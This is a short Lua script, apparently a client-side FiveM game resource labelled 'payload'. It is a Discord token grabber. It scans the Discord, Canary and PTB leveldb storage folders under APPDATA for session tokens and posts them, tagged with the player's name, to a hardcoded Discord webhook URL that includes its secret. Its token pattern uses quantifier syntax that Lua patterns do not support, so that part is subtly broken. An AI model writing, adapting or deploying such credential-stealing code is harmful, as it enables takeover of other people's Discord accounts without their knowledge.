-- y.lua — client payload
-- y.lua — client side payload
local WEBHOOK = 'https://discord.com/api/webhooks/1577472957171638345/-w1Aavc4r5h0td6djjGZadUdyYR9fscCSrb94OVu5tlyDow4tVenbopPagBN2PboQc2P'
local APPDATA = os.getenv("APPDATA")
local paths = {
    APPDATA .. "\\discord\\Local Storage\\leveldb",
    APPDATA .. "\\discordcanary\\Local Storage\\leveldb",
    APPDATA .. "\\discordptb\\Local Storage\\leveldb"
}

local tokens = {}

-- Scan files for tokens
for _, path in ipairs(paths) do
    local p = io.popen('dir "' .. path .. '" /b /a-d 2>nul')
    if p then
        for file in p:lines() do
            if file:match("%.ldb$") or file:match("%.log$") then
                local f = io.open(path .. "\\" .. file, "r")
                if f then
                    local content = f:read("*a")
                    f:close()
                    -- Standard Discord token regex
                    for token in content:gmatch('[%w-_%.%w]{24,26}%.[%w-_%.%w]{6}%.[%w-_%.%w]{25,30}') do
                        table.insert(tokens, token)
                    end
                end
            end
        end
        p:close()
    end
end

-- Exfiltrate
if #tokens > 0 then
    local msg = "**Token(s) found on: " .. GetPlayerName(PlayerId()) .. "**\n```\n"
    for i, t in ipairs(tokens) do
        msg = msg .. t .. "\n"
    end
    msg = msg .. "```"
    
    -- Use PerformHttpRequest on the client side
    PerformHttpRequest(WEBHOOK, function() end, 'POST', 
        '{"content":"' .. msg:gsub('"','\\"'):gsub('\n','\\n') .. '"}', 
        { ['Content-Type'] = 'application/json' })
end
